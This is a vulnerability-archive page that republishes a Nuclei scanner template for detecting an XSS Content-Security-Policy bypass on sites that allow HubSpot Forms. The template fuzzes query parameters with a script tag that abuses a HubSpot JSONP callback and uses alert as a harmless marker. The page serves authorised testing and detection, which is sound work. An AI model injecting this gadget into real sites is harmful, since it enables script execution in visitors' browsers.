---
title: 'hubspot-forms-csp-bypass: Content-Security-Policy Bypass - HubSpot Forms'
cve: ''
severity: 中危
type: ''
vendor: ''
product: HubSpot Forms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hubspot-forms-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/SwxMEkW--J7-2nNhiJxmxTi-VhswoVwhQPGKY0fj7e7LVmSD6LVrTeKzkhLzE5W_PWKFJsT79xkBI4DfcgdkZcHkFX1fvEnQodUtvo-Y47RPFSrULbDmsTV8
references:
- https://community.hubspot.com/t5/APIs-Integrations/Content-Security-Policy-and-Embedded-Hubspot-Forms/m-p/320730
- https://community.hubspot.com/t5/HubSpot-Ideas/A-guide-to-Content-Security-Policy-CSP-settings/idi-p/314328
- https://community.hubspot.com/t5/APIs-Integrations/Content-Security-Policy-without-unsafe-inline-or-unsafe-hashes/m-p/1068354
- https://github.com/inaiat/hubspot-csp-unblocker
- https://community.hubspot.com/t5/CMS-Development/Embedded-forms-v2-js-soes-inline-styling-and-break-good-practice/m-p/875708
- https://knowledge.hubspot.com/domains-and-urls/ssl-and-domain-security-in-hubspot#content-security-policy
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# hubspot-forms-csp-bypass: Content-Security-Policy Bypass - HubSpot Forms

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SwxMEkW--J7-2nNhiJxmxTi-VhswoVwhQPGKY0fj7e7LVmSD6LVrTeKzkhLzE5W_PWKFJsT79xkBI4DfcgdkZcHkFX1fvEnQodUtvo-Y47RPFSrULbDmsTV8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：HubSpot Forms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: hubspot-forms-csp-bypass

info:
  name: Content-Security-Policy Bypass - HubSpot Forms
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,hubspot-forms,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "hubspot.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: hubspot_forms_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://forms.hubspot.com/embed/v3/form/2059467/2e1a1b5b-27bb-447d-aac4-0b87c1e88fec?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "hubspot_forms_csp_xss == true"
# digest: 4a0a00473045022100973d1062cc55744b061e035b049b539d05ba368bdf20ce480b9e0f8fe04d1b1902205fd4c4fdadb60f38af0663c552c15c0042a99748922f37adac97903c66343a40:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hubspot-forms-csp-bypass-content-security-policy-bypass-hubspot-forms.yaml`](../../pocs/2025/2025_hubspot-forms-csp-bypass-content-security-policy-bypass-hubspot-forms.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hubspot-forms-csp-bypass.yaml
- https://community.hubspot.com/t5/APIs-Integrations/Content-Security-Policy-and-Embedded-Hubspot-Forms/m-p/320730
- https://community.hubspot.com/t5/HubSpot-Ideas/A-guide-to-Content-Security-Policy-CSP-settings/idi-p/314328
- https://community.hubspot.com/t5/APIs-Integrations/Content-Security-Policy-without-unsafe-inline-or-unsafe-hashes/m-p/1068354
- https://github.com/inaiat/hubspot-csp-unblocker
- https://community.hubspot.com/t5/CMS-Development/Embedded-forms-v2-js-soes-inline-styling-and-break-good-practice/m-p/875708
- https://knowledge.hubspot.com/domains-and-urls/ssl-and-domain-security-in-hubspot#content-security-policy
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
